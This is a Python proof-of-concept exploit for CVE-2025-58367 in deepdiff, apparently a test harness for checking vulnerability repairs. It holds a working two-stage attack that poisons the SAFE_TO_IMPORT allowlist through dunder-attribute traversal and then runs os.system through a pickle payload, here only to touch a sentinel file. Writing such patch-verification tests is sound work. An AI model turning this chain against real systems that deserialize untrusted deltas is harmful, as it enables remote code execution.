"""
CVE-2025-58367 -- deepdiff Class Pollution + Pickle RCE exploit PoC.

Exit 0 always; result communicated via JSON on stdout.
Outcome:
  "vulnerable" -- Stage 1 poisoned SAFE_TO_IMPORT AND Stage 2 executed RCE
  "blocked"    -- At least one stage was stopped (patched behaviour)

Attack chain:
  Stage 1: Craft a serialized Delta whose set_item_added path traverses
           dunder attributes (__repr__.__globals__) to reach the module-level
           SAFE_TO_IMPORT set in deepdiff/serialization.py and add
           'posix.system' via .union(), replacing the module attribute.
  Stage 2: Deserialize a pickle payload containing posix.system. deepdiff's
           safe unpickler now permits it (allowlist poisoned in stage 1),
           executing the embedded command (RCE).
"""
import json
import os
import pickle
import sys
import tempfile

_repo = os.environ.get("VULNREPAIR_REPO_PATH", os.getcwd())
sys.path.insert(0, _repo)


def _emit(harness_ok: bool, outcome: str, detail: str = "") -> None:
    d = {"schema_version": "1.0", "harness_ok": harness_ok, "outcome": outcome}
    if detail:
        d["detail"] = detail
    print(json.dumps(d))


def main() -> int:
    try:
        import deepdiff.serialization as _dser
        from deepdiff import Delta
        from deepdiff.helper import Opcode
    except ImportError as exc:
        _emit(False, "harness_error", f"import_error:{exc}")
        return 0

    sentinel = os.path.join(tempfile.gettempdir(), "deepdiff_cve_2025_58367_pwned")
    if os.path.exists(sentinel):
        os.remove(sentinel)

    # Stage 1: pollution payload -- traverses dunder attrs to mutate SAFE_TO_IMPORT
    try:
        pollute_payload = pickle.dumps(
            {
                "values_changed": {"root['tmp']": {"new_value": Opcode("", 0, 0, 0, 0)}},
                "set_item_added": {
                    (
                        ("root",                   "GETATTR"),
                        ("tmp",                    "GET"),
                        ("__repr__",               "GETATTR"),
                        ("__globals__",            "GETATTR"),
                        ("sys",                    "GET"),
                        ("modules",                "GETATTR"),
                        ("deepdiff.serialization", "GET"),
                        ("SAFE_TO_IMPORT",         "GETATTR"),
                    ): set(["posix.system"])
                },
            }
        )
    except Exception as exc:
        _emit(False, "harness_error", f"build_stage1_error:{exc}")
        return 0

    # Stage 2: RCE payload using posix.system (forbidden unless allowlist poisoned)
    class _RCE:
        def __reduce__(self):
            return (os.system, (f"touch {sentinel}",))

    try:
        rce_payload = pickle.dumps({"_": _RCE()})
    except Exception as exc:
        _emit(False, "harness_error", f"build_stage2_error:{exc}")
        return 0

    # Execute Stage 1: attempt pollution
    polluted = False
    try:
        mydict = {"tmp": "foobar"}
        mydict + Delta(pollute_payload)
        polluted = "posix.system" in _dser.SAFE_TO_IMPORT
    except Exception:
        polluted = False

    # Execute Stage 2: attempt RCE (only if polluted)
    executed = False
    if polluted:
        try:
            Delta(rce_payload)
            executed = os.path.exists(sentinel)
        except Exception:
            executed = False

    if os.path.exists(sentinel):
        os.remove(sentinel)

    if polluted and executed:
        _emit(True, "vulnerable",
              "SAFE_TO_IMPORT poisoned via class pollution and posix.system executed via pickle RCE")
    else:
        detail = "blocked"
        if not polluted:
            detail = "stage1_blocked:SAFE_TO_IMPORT mutation prevented"
        elif not executed:
            detail = "stage2_blocked:posix.system rejected by safe unpickler"
        _emit(True, "blocked", detail)

    return 0


if __name__ == "__main__":
    sys.exit(main())
